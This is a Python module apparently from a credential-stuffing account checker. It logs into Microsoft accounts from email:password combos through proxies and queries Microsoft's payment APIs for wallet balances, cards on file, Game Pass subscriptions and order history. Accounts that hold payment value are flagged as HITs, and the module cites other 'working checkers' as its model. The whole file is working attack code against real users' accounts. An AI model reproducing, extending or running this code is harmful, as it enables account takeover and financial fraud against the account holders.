"""Full account check — the Pluz ``check_xbox_orders_only`` / Void
``ms_account.go`` flow merged into one verdict.

One login, then the payment delegate API used by the live store page:

  paymentTransactions      -> order history + recurring subscriptions
  paymentInstrumentsEx     -> wallet balance (stored_value) + cards on file

Verdict (same rule ThZ/Pluz use): HIT when the account has a card on file, a
non-zero wallet balance or orders paid from the Microsoft balance; otherwise
VALID.  Login failures map to INVALID / LOCKED / BLOCKED.

The PIFD token is minted with its own (client_id, scope, redirect) triple and
sent as ``MSADELEGATE1.0="..."`` — a bearer token / other scope is refused.
"""
from __future__ import annotations

from typing import Any, Dict, List, Optional, Tuple

from ..models import Combo, Result, Status
from . import extract
from .base import BaseModule, Ctx
from .ms_auth import FatalError, get_account_token, get_token

PAYMENT_TX_URL = (
    "https://paymentinstruments.mp.microsoft.com/v6.0/users/me/paymentTransactions"
)
PAYMENT_INSTR_URL = (
    "https://paymentinstruments.mp.microsoft.com/v6.0/users/me/"
    "paymentInstrumentsEx?status=active,removed&language=en-US"
)
PAYMENT_CV = "FbMB+cD6byLL1mn4W/NuGH.2"


def payment_headers(token: str) -> dict:
    """Auth headers for the payment delegate APIs."""
    return {
        "Authorization": f'MSADELEGATE1.0="{token}"',
        "Accept": "application/json",
        "ms-cV": PAYMENT_CV,
        "Origin": "https://account.microsoft.com",
        "Referer": "https://account.microsoft.com/",
    }


def _combo_key(combo: Combo) -> str:
    return combo.raw or combo.email


def fetch_payment(ctx: Ctx, combo: Combo,
                  proxy: Optional[str] = None) -> Tuple[Dict[str, Any], List[Any]]:
    """Fetch ``(paymentTransactions, paymentInstrumentsEx)`` with the PIFD token.

    Cached in ``ctx.auth`` so account / balance / orders / codes / xbox all
    share one round-trip.  Returns ``({}, [])`` when the delegate token is
    refused or the API rejects the call.
    """
    tx_key = "pay:tx:" + _combo_key(combo)
    instr_key = "pay:instr:" + _combo_key(combo)
    tx = ctx.auth.get(tx_key)
    instr = ctx.auth.get(instr_key)
    if tx is not None and instr is not None:
        return tx, instr

    token = get_token(ctx, combo, proxy, "payment")
    if not token:
        return {}, []

    client = ctx.client(proxy)
    headers = payment_headers(token)

    tx: Dict[str, Any] = {}
    response = client.get(PAYMENT_TX_URL, headers=headers)
    if response.status == 200:
        payload = response.json({})
        tx = payload if isinstance(payload, dict) else {}

    instr: List[Any] = []
    response = client.get(PAYMENT_INSTR_URL, headers=headers)
    if response.status == 200:
        payload = response.json([])
        instr = payload if isinstance(payload, list) else (
            payload.get("paymentInstruments") or [] if isinstance(payload, dict) else []
        )

    ctx.auth.put(tx_key, tx)
    ctx.auth.put(instr_key, instr)
    return tx, instr


def summarize_payment(tx: Dict[str, Any], instr: Any) -> Dict[str, Any]:
    """Turn the two payment payloads into the fields every module reports."""
    parsed_tx = extract.payment_transactions(tx)
    parsed_pi = extract.payment_instruments(instr)

    orders = parsed_tx["orders"]
    subs = parsed_tx["subscriptions"]

    titles = list(subs) + [o.get("product", "") for o in orders]
    gp_names = [
        name for name in titles
        if name and any(hint in name.lower() for hint in extract.GAMEPASS_HINTS)
    ]
    gamepass = extract.gamepass_label(gp_names)

    # Orders paid out of the Microsoft balance (stored_value instrument) are a
    # hit even when the balance is now zero (ThZ's count_ms_balance_orders);
    # Robux purchases are ignored.
    balance_piids = set()
    for inst in (instr if isinstance(instr, list) else []) or []:
        if not isinstance(inst, dict):
            continue
        pm = inst.get("paymentMethod") or {}
        if str(pm.get("paymentMethodType") or "").lower() in extract.STORED_VALUE_TYPES:
            if inst.get("id"):
                balance_piids.add(str(inst["id"]))
    balance_orders = [
        o for o in orders
        if o.get("piid") in balance_piids and "robux" not in (o.get("product") or "").lower()
    ]

    region = ""
    for order in orders:
        region = (order.get("country") or "").upper()
        if region:
            break

    has_balance = extract.money(parsed_pi["balance"]) > 0
    has_card = parsed_pi["card_count"] > 0

    return {
        "orders": orders,
        "subscriptions": subs,
        "gamepass": gamepass,
        "balance": parsed_pi["balance"],
        "currency": parsed_pi["currency"],
        "cards": parsed_pi["cards"],
        "card_count": parsed_pi["card_count"],
        "region": region,
        "has_balance": has_balance,
        "has_card": has_card,
        "balance_piids": balance_piids,
        "balance_orders": balance_orders,
    }


class AccountModule(BaseModule):
    name = "account"
    label = "Full account"
    description = "Login + wallet balance + subscriptions + order history in one pass"
    icon = "👤"
    aliases = ("full", "msaccount", "ms")

    def check(self, combo: Combo, ctx: Ctx, proxy: Optional[str] = None) -> Result:
        session = get_account_token(ctx, combo, proxy)
        tx, instr = fetch_payment(ctx, combo, proxy)
        summary = summarize_payment(tx, instr)

        orders = summary["orders"]
        gamepass = summary["gamepass"]
        cards = summary["cards"]

        # HIT rule mirrors the working checkers: a card on file, a positive
        # wallet balance or a Microsoft-balance purchase is a paid account;
        # plain order history is only VALID.
        hit = bool(summary["has_card"] or summary["has_balance"] or
                   summary["balance_orders"] or gamepass)
        status = Status.HIT if hit else Status.VALID

        detail = "login ok"
        if summary["has_balance"]:
            detail = f"balance {summary['balance']} {summary['currency']}".strip()
        elif cards:
            detail = f"card on file: {cards[0]}"
        elif gamepass:
            detail = f"subscription: {gamepass}"
        elif orders:
            detail = f"{len(orders)} order(s)"

        region = summary["region"] or session.region
        return self.result(
            combo, status, detail, proxy or "",
            balance=summary["balance"] or None,
            currency=summary["currency"] or None,
            gamepass=gamepass or None,
            subscriptions=summary["subscriptions"] or None,
            orders=len(orders) or None,
            cards=", ".join(cards) or None,
            card_count=summary["card_count"] or None,
            region=region or None,
            token=(session.access_token or "")[:12] + "…" if session.access_token else None,
        )
